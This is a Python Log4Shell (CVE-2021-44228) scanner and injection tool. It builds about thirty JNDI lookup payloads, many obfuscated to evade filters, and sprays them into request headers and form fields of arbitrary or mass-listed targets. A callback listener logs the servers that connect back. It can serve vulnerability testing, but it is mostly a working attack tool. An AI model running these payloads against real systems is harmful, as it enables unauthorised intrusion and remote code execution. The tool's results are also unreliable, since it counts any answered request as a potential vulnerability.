#!/usr/bin/env python3
"""
Log4jScan — Automated Log4Shell + JNDI Injection Scanner
Detect CVE-2021-44228, test JNDI injection, obfuscated payloads, mass scanning.
"""

import sys
import os
import json
import time
import argparse
import secrets
import socket
import threading
from datetime import datetime, timezone
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, quote
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests
except ImportError:
    sys.exit("[!] pip install requests")

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TimeElapsedColumn
    from rich.text import Text
    from rich import box
except ImportError:
    sys.exit("[!] pip install rich")

console = Console()
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ASCII_ART = [
    "████   ███  ████    ███  ███  █   █   ",
    "█░░░█ █ ░░█ █░░░█    █░░█ ░░█  █ █ ░  ",
    "████░░█░ ░█░█░░░█░   █░░█░ ░█░  █ ░ ░ ",
    "█░░░█ █░░ █░█░░ █░█  █░░█░░ █░░█ █ ░  ",
    "████░░ ███ ░████ ░░██ ░░ ███ ░█ ░ █   ",
    " ░░░░ ░ ░░░ ░░░░░ ░ ░░ ░  ░░░ ░░ ░ ░  ",
    "  ░░░░   ░░░  ░░░░   ░░    ░░░  ░   ░  ",
]

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Accept": "*/*",
}

CALLBACK_LOG = []

# ─────────────────────────────────────────────
# JNDI Payloads
# ─────────────────────────────────────────────
def gen_token():
    return secrets.token_hex(8)


def generate_jndi_payloads(callback_host, callback_port, token=None):
    if not token:
        token = gen_token()
    cb = callback_host + ":" + str(callback_port)

    payloads = {
        "Basic JNDI": "${" + "jndi:ldap://" + cb + "/" + token + "}",
        "Basic RMI": "${" + "jndi:rmi://" + cb + "/" + token + "}",
        "Basic DNS": "${" + "jndi:dns://" + cb + "/" + token + "}",
        "Basic IIOP": "${" + "jndi:iiop://" + cb + "/" + token + "}",
        "Basic LDAPS": "${" + "jndi:ldaps://" + cb + "/" + token + "}",

        "Upper case": "${JNDI:ldap://" + cb + "/" + token + "}",
        "Mixed case": "${jNdi:ldap://" + cb + "/" + token + "}",

        "Lower Lookup": "${" + "lower:j}ndi:ldap://" + cb + "/" + token + "}",
        "Upper Lookup": "${" + "upper:j}ndi:ldap://" + cb + "/" + token + "}",
        "Env Lookup": "${" + "env:BARFOO:-j}ndi:ldap://" + cb + "/" + token + "}",
        "Sys Lookup": "${" + "sys:BARFOO:-j}ndi:ldap://" + cb + "/" + token + "}",
        "Block Lookup": "${" + "block:j}ndi:ldap://" + cb + "/" + token + "}",

        "Recursion 1": "${j${" + "::-n}${" + "::-d}${" + "::-i}:ldap://" + cb + "/" + token + "}",
        "Recursion 2": "${${lower:j}ndi:ldap://" + cb + "/" + token + "}",

        "Gopher": "${" + "jndi:gopher://" + cb + "/" + token + "}",
        "LDAP 1": "${" + "jndi:ldap://" + cb + ":1389/" + token + "}",
        "LDAP 2": "${" + "jndi:ldap://" + cb + ":1390/" + token + "}",
        "LDAP 3": "${" + "jndi:ldap://" + cb + ":1391/" + token + "}",
        "LDAP 4": "${" + "jndi:ldap://" + cb + ":1392/" + token + "}",
        "LDAP 5": "${" + "jndi:ldap://" + cb + ":1393/" + token + "}",

        "Obfuscation 1": "${j${" + "::-n}}di:ldap://" + cb + "/" + token + "}",
        "Obfuscation 2": "${j${lower:n}di:ldap://" + cb + "/" + token + "}",
        "Obfuscation 3": "${j${upper:n}di:ldap://" + cb + "/" + token + "}",
        "Obfuscation 4": "${jnd${" + "::-i}}:ldap://" + cb + "/" + token + "}",
        "Obfuscation 5": "${j${" + "::-n}d${" + "::-i}}:ldap://" + cb + "/" + token + "}",
        "Obfuscation 6": "${${::-j}${::-n}${::-d}${::-i}:ldap://" + cb + "/" + token + "}",
        "Obfuscation 7": "${j${env:BARFOO:-n}${env:BARFOO:-d}${env:BARFOO:-i}:ldap://" + cb + "/" + token + "}",
        "Obfuscation 8": "${${lower:j}ndi:ldap://" + cb + "/" + token + "}",
        "Obfuscation 9": "${${upper:j}ndi:ldap://" + cb + "/" + token + "}",
        "Obfuscation 10": "${j${::-n}${::-d}${::-i}:ldap://" + cb + "/" + token + "}",
    }

    return payloads, token


# ─────────────────────────────────────────────
# Callback Server
# ─────────────────────────────────────────────
class CallbackHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def _handle(self):
        token = self.path.strip("/")
        client_ip = self.client_address[0]
        timestamp = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        method = self.command
        headers = dict(self.headers)
        content_length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(content_length).decode("utf-8", errors="replace") if content_length else ""

        entry = {
            "time": timestamp,
            "ip": client_ip,
            "method": method,
            "path": self.path,
            "token": token,
            "headers": headers,
            "body": body[:2000] if body else None,
        }
        CALLBACK_LOG.append(entry)

        console.print()
        console.print(f"[bold green]  ┌─── LOG4SHELL CALLBACK ───[/bold green]")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Time:[/bold cyan]    {timestamp}")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Source:[/bold cyan]  {client_ip}")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Method:[/bold cyan]  {method} {self.path}")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Token:[/bold cyan]   {token}")
        if headers.get("User-Agent"):
            console.print(f"[bold green]  │[/bold green] [bold cyan]UA:[/bold cyan]      {headers['User-Agent']}")
        if headers.get("Host"):
            console.print(f"[bold green]  │[/bold green] [bold cyan]Host:[/bold cyan]    {headers['Host']}")
        if body:
            console.print(f"[bold green]  │[/bold green] [bold cyan]Body:[/bold cyan]    {body[:200]}")
        console.print(f"[bold green]  └───────────────────────────[/bold green]")
        sys.stdout.flush()

        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"OK")

    def do_GET(self):
        self._handle()
    def do_POST(self):
        self._handle()
    def do_HEAD(self):
        self._handle()
    def do_OPTIONS(self):
        self._handle()


def start_callback_server(host, port):
    server = HTTPServer((host, port), CallbackHandler)
    server.daemon_threads = True
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


# ─────────────────────────────────────────────
# Scanner
# ─────────────────────────────────────────────
class Log4jScanner:
    def __init__(self, callback_host, callback_port, timeout=10):
        self.callback_host = callback_host
        self.callback_port = callback_port
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update(HEADERS)
        self.session.verify = False

    def _inject(self, url, header_name, payload):
        headers = {header_name: payload}
        try:
            resp = self.session.get(url, headers=headers, timeout=self.timeout, allow_redirects=False)
            return resp.status_code, len(resp.text)
        except:
            return 0, 0

    def _inject_body(self, url, payload):
        try:
            data = {"username": payload, "email": payload, "search": payload, "q": payload, "query": payload, "input": payload}
            resp = self.session.post(url, data=data, timeout=self.timeout, allow_redirects=False)
            return resp.status_code, len(resp.text)
        except:
            return 0, 0

    def scan_url(self, url, payloads, injection_points=None):
        results = []
        points = injection_points or [
            ("User-Agent", "header"),
            ("Referer", "header"),
            ("X-Forwarded-For", "header"),
            ("X-Forwarded-Host", "header"),
            ("X-Forwarded-Server", "header"),
            ("X-Real-IP", "header"),
            ("X-Client-IP", "header"),
            ("X-Custom-IP-Authorization", "header"),
            ("Content-Type", "header"),
            ("X-Api-Version", "header"),
            ("X-Auth-Token", "header"),
            ("Authorization", "header"),
            ("Cookie", "header"),
            ("X-Request-ID", "header"),
            ("X-Trace-Id", "header"),
            ("Origin", "header"),
            ("body", "body"),
        ]

        for payload_name, payload in payloads.items():
            for point_name, point_type in points:
                if point_type == "header":
                    status, length = self._inject(url, point_name, payload)
                else:
                    status, length = self._inject_body(url, payload)

                if status and status != 0:
                    results.append({
                        "url": url,
                        "payload_name": payload_name,
                        "payload": payload,
                        "injection_point": point_name,
                        "injection_type": point_type,
                        "status": status,
                        "length": length,
                    })

                time.sleep(0.05)

        return results


# ─────────────────────────────────────────────
# Display
# ─────────────────────────────────────────────
def show_banner():
    console.clear()
    for line in ASCII_ART:
        console.print(f"[bold red]{line}[/bold red]", justify="center")
    console.print()
    console.print("[bold white]  Log4Shell + JNDI Injection Scanner · CVE-2021-44228[/bold white]", justify="center")
    console.print("[bold red]  Made by b0dj0x · https://b0dj0x.cc[/bold red]", justify="center")
    console.print()


def show_payloads(payloads):
    table = Table(title="JNDI Payloads", box=box.ROUNDED, border_style="cyan", padding=(0, 1))
    table.add_column("#", style="dim", width=4)
    table.add_column("Name", style="bold yellow", min_width=18)
    table.add_column("Payload", style="bold white", no_wrap=False)

    for i, (name, payload) in enumerate(payloads.items(), 1):
        display = payload[:80] + "..." if len(payload) > 80 else payload
        table.add_row(str(i), name, display)

    console.print(table)
    console.print()


def show_results_table(results):
    if not results:
        return

    table = Table(title="Scan Results", box=box.ROUNDED, border_style="green", padding=(0, 1))
    table.add_column("URL", style="bold white", min_width=30)
    table.add_column("Injection", style="bold cyan", width=20)
    table.add_column("Payload", style="dim", min_width=25)
    table.add_column("Status", width=8)
    table.add_column("Length", width=8)

    for r in results:
        table.add_row(r["url"], r["injection_point"], r["payload_name"], str(r["status"]), str(r["length"]))

    console.print(table)
    console.print()


def export_results(url, payloads, token, results, output):
    data = {
        "log4jscan": {
            "target": url,
            "scanned": datetime.now(timezone.utc).isoformat(),
            "token": token,
            "payload_count": len(payloads),
            "results": results,
            "callbacks": CALLBACK_LOG,
        }
    }

    if output == "auto" or not output:
        path = f"log4jscan-{int(time.time())}.json"
    else:
        path = output
    with open(path, "w") as f:
        json.dump(data, f, indent=2, default=str)
    console.print(f"[green]  Results exported to {path}[/green]")


# ─────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        prog="log4jscan",
        description="Log4jScan — Log4Shell + JNDI Injection Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  log4jscan https://target.com                            Single scan
  log4jscan https://target.com -c 1.2.3.4 -p 9999         Custom callback
  log4jscan targets.txt --mass                              Mass scan from file
  log4jscan https://target.com --serve                      Start callback server
        """,
    )

    parser.add_argument("target", help="Target URL or file with URLs (one per line)")
    parser.add_argument("-c", "--callback-host", default="127.0.0.1", help="Callback host")
    parser.add_argument("-p", "--callback-port", type=int, default=9999, help="Callback port")
    parser.add_argument("--serve", action="store_true", help="Start callback server only")
    parser.add_argument("--mass", action="store_true", help="Mass scan from file")
    parser.add_argument("--threads", type=int, default=10, help="Thread count for mass scan")
    parser.add_argument("--export", nargs="?", const="auto", help="Export results to JSON")
    parser.add_argument("--timeout", type=int, default=10, help="Request timeout")
    parser.add_argument("--list-payloads", action="store_true", help="List all payloads")
    parser.add_argument("--no-body", action="store_true", help="Skip body injection")

    args = parser.parse_args()

    show_banner()

    if args.serve:
        console.print(f"[bold cyan]  Starting callback server on {args.callback_host}:{args.callback_port}[/bold cyan]")
        server = start_callback_server(args.callback_host, args.callback_port)
        console.print("[bold green]  Callback server running — waiting for Log4Shell callbacks...[/bold green]")
        console.print("[dim]  Press Ctrl+C to stop[/dim]")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            console.print(f"\n[cyan]  Total callbacks: {len(CALLBACK_LOG)}[/cyan]")
            if args.export:
                data = {"callbacks": CALLBACK_LOG}
                with open(args.export, "w") as f:
                    json.dump(data, f, indent=2)
                console.print(f"[green]  Exported to {args.export}[/green]")
            return

    scanner = Log4jScanner(args.callback_host, args.callback_port, args.timeout)
    payloads, token = generate_jndi_payloads(args.callback_host, args.callback_port)

    console.print(f"[bold cyan]  Callback:[/bold cyan] {args.callback_host}:{args.callback_port}")
    console.print(f"[bold cyan]  Token:[/bold cyan]    {token}")
    console.print()

    if args.list_payloads:
        show_payloads(payloads)
        return

    targets = []
    if args.mass:
        if os.path.isfile(args.target):
            with open(args.target) as f:
                targets = [line.strip() for line in f if line.strip() and not line.startswith("#")]
        else:
            console.print(f"[red]  File not found: {args.target}[/red]")
            sys.exit(1)
    else:
        target = args.target if "://" in args.target else f"https://{args.target}"
        targets = [target]

    console.print(f"[yellow]  Scanning {len(targets)} target(s) with {len(payloads)} payloads...[/yellow]")
    console.print()

    all_results = []

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        BarColumn(),
        TextColumn("{task.completed}/{task.total}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task("[cyan]Scanning...", total=len(targets))

        if args.mass and args.threads > 1:
            with ThreadPoolExecutor(max_workers=args.threads) as executor:
                futures = {executor.submit(scanner.scan_url, t, payloads): t for t in targets}
                for future in as_completed(futures):
                    url = futures[future]
                    try:
                        results = future.result()
                        all_results.extend(results)
                    except Exception as e:
                        console.print(f"[red]  Error scanning {url}: {e}[/red]")
                    progress.update(task, advance=1)
        else:
            for target_url in targets:
                results = scanner.scan_url(target_url, payloads)
                all_results.extend(results)
                progress.update(task, advance=1)

    console.print()

    if all_results:
        show_results_table(all_results)
        console.print(f"[bold red]  ⚠  {len(all_results)} potential Log4Shell vectors found![/bold red]")
        console.print("[dim]  Check callback server for actual JNDI connections[/dim]")
    else:
        console.print("[green]  No Log4Shell vectors detected in HTTP responses.[/green]")
        console.print("[dim]  Target may not be vulnerable, or payloads were blocked.[/dim]")

    console.print()
    console.print(f"[cyan]  Callbacks received: {len(CALLBACK_LOG)}[/cyan]")
    console.print()

    if args.export:
        export_results(targets[0] if len(targets) == 1 else "multiple", payloads, token, all_results, args.export)

    console.print("[bold green]  Scan complete.[/bold green]")


if __name__ == "__main__":
    main()
